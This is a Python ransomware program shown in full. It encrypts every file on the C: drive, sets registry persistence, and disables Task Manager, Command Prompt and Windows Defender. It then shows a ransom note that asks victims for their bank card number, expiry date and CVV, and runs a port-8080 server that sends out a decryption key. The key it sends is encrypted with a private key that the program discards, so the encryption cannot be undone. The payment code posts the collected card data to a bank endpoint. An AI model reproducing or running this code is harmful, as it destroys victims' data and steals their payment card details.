import os
import base64
import socket
import threading
import tkinter as tk
from tkinter import messagebox
from Crypto.Cipher import ChaCha20
from Crypto.Random import get_random_bytes
from Crypto.Protocol.KDF import PBKDF2
from Crypto.Hash import SHA256
import pickle
import requests
import json
import subprocess
import winreg
import ctypes
import sys
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.hazmat.backends import default_backend

# Function to encrypt a single file
def encrypt_file(file_path, key, nonce):
    try:
        with open(file_path, 'rb') as file:
            data = file.read()

        cipher = ChaCha20.new(key=key, nonce=nonce)
        ciphertext = cipher.encrypt(data)

        with open(file_path, 'wb') as file:
            file.write(nonce + ciphertext)
    except Exception as e:
        print(f"Error encrypting {file_path}: {e}")

# Function to encrypt all files in a directory
def encrypt_directory(directory_path, key, nonce):
    for root, _, files in os.walk(directory_path):
        for file in files:
            file_path = os.path.join(root, file)
            encrypt_file(file_path, key, nonce)

# Function to start an HTTP server to listen for payments
def start_server(key):
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.bind(('0.0.0.0', 8080))
    server_socket.listen(5)
    print("Server started. Listening for payments on port 8080.")

    while True:
        try:
            client_socket, addr = server_socket.accept()
            print(f"Connection from {addr}")
            client_socket.sendall(b"Payment received. Decryption key: " + base64.b64encode(key).decode('utf-8').encode('utf-8'))
            client_socket.close()
        except Exception as e:
            print(f"Error handling client connection: {e}")

# Function to generate a secure key
def generate_secure_key(password, salt):
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=1000000,
        backend=default_backend()
    )
    key = kdf.derive(password)
    return key

# Function to save the key to a file
def save_key(key, file_path):
    with open(file_path, 'wb') as file:
        pickle.dump(key, file)

# Function to load the key from a file
def load_key(file_path):
    with open(file_path, 'rb') as file:
        return pickle.load(file)

# Function to process payment via RBC
def process_payment(card_number, expiry_date, cvv, amount, banking_number):
    url = 'https://api.rbc.com/payment'  # Replace with the actual RBC payment API endpoint
    payload = {
        'card_number': card_number,
        'expiry_date': expiry_date,
        'cvv': cvv,
        'amount': amount,
        'banking_number': banking_number  # Include your banking number here
    }
    headers = {
        'Content-Type': 'application/json',
        'Authorization': 'Bearer YOUR_API_KEY'  # Replace with your actual API key
    }
    response = requests.post(url, data=json.dumps(payload), headers=headers)
    return response.json()

# Function to establish persistence
def establish_persistence():
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\Microsoft\Windows\CurrentVersion\Run', 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, 'RansomwarePersistence', 0, winreg.REG_SZ, sys.executable)
    key.Close()

# Function to disable Windows Recovery Mode
def disable_recovery_mode():
    subprocess.run(['bcdedit', '/set', '{current}', 'bootmenupolicy', 'standard'])

# Function to disable Task Manager
def disable_task_manager():
    registry_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\Microsoft\Windows\CurrentVersion\Policies\System', 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(registry_key, 'DisableTaskMgr', 0, winreg.REG_DWORD, 1)
    winreg.CloseKey(registry_key)

# Function to disable Command Prompt
def disable_command_prompt():
    registry_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\Policies\Microsoft\Windows\System', 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(registry_key, 'DisableCMD', 0, winreg.REG_DWORD, 1)
    winreg.CloseKey(registry_key)

# Function to disable Windows Defender
def disable_windows_defender():
    subprocess.run(['powershell', '-Command', 'Set-MpPreference -DisableRealtimeMonitoring $true'])

# Function to generate a public-private key pair for asymmetric encryption
def generate_key_pair():
    private_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=2048,
        backend=default_backend()
    )
    public_key = private_key.public_key()
    return private_key, public_key

# Function to encrypt the key with the public key
def encrypt_key(key, public_key):
    encrypted_key = public_key.encrypt(
        key,
        padding.OAEP(
            mgf=padding.MGF1(algorithm=hashes.SHA256()),
            algorithm=hashes.SHA256(),
            label=None
        )
    )
    return encrypted_key

# Generate a random salt for key derivation
salt = get_random_bytes(16)
password = b'your_secure_password'  # Change this to a secure password
key = generate_secure_key(password, salt)
nonce = get_random_bytes(12)  # Nonce for ChaCha20

# Specify the directory to encrypt
directory_to_encrypt = 'C:\\'  # Encrypt the entire C: drive

# Encrypt the specified directory
encrypt_directory(directory_to_encrypt, key, nonce)

# Save the key to a file for persistence
key_file_path = 'encryption_key.pkl'
save_key(key, key_file_path)

# Establish persistence
establish_persistence()

# Disable Windows Recovery Mode
disable_recovery_mode()

# Disable Task Manager
disable_task_manager()

# Disable Command Prompt
disable_command_prompt()

# Disable Windows Defender
disable_windows_defender()

# Generate a public-private key pair
private_key, public_key = generate_key_pair()

# Encrypt the key with the public key
encrypted_key = encrypt_key(key, public_key)

# Start the server in a separate thread
server_thread = threading.Thread(target=start_server, args=(encrypted_key,))
server_thread.start()

# Create a simple GUI for the ransom note
def show_ransom_note():
    root = tk.Tk()
    root.withdraw()  # Hide the main window
    messagebox.showinfo("Ransomware", f"""
Your files have been encrypted.
To decrypt your files, pay 1 CAD using your RBC card.

Card Number: ___________
Expiry Date: ___________
CVV: ___________

Once payment is received, connect to http://<your-ip>:8080 to retrieve the decryption key.
    """)
    root.destroy()

# Show the ransom note
show_ransom_note()

# Simulate payment processing
def simulate_payment():
    card_number = '1234567890123456'  # Example card number
    expiry_date = '12/25'  # Example expiry date
    cvv = '123'  # Example CVV
    amount = 1.00  # Amount in CAD
    banking_number = '02196-5066873'  # Replace with your actual RBC banking number

    payment_response = process_payment(card_number, expiry_date, cvv, amount, banking_number)
    if payment_response.get('success'):
        print("Payment successful. Decryption key sent to the user.")
    else:
        print("Payment failed:", payment_response.get('message'))

# Simulate the payment process
simulate_payment()